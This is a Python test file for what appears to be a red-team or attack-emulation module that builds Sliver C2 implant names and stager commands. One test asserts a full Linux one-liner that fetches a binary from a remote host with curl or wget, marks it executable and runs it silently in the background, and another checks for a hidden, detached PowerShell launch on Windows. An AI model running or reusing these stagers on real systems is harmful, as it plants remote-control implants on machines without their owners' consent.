from attacks.sliver.sliver_c2 import implant_name
from attacks.sliver.sliver_c2 import build_stager_cmd


def test_implant_name_is_deterministic_and_safe():
    n = implant_name("http", "linux", "10.10.40.20", "abc123")
    assert n == "slv_http_linux_10_10_40_20_abc123"
    assert n == implant_name("http", "linux", "10.10.40.20", "abc123")  # stable given run_id


def test_implant_name_differs_per_run():
    assert implant_name("http", "linux", "10.10.40.20", "r1") != \
           implant_name("http", "linux", "10.10.40.20", "r2")


def test_build_stager_cmd_linux_detaches_and_falls_back():
    c = build_stager_cmd("linux", "http://10.10.20.20:8080/slv", "slv")
    assert c == ("( curl -fsS http://10.10.20.20:8080/slv -o /tmp/slv || "
                 "wget -qO /tmp/slv http://10.10.20.20:8080/slv ) && "
                 "chmod +x /tmp/slv && setsid nohup /tmp/slv >/dev/null 2>&1 < /dev/null &")


def test_build_stager_cmd_windows_is_hidden_and_detached():
    c = build_stager_cmd("windows", "http://10.10.20.20:8080/slv.exe", "slv.exe")
    assert "powershell" in c.lower()
    assert "-WindowStyle Hidden" in c
    assert "Start-Process" in c  # detached run
    assert "slv.exe" in c
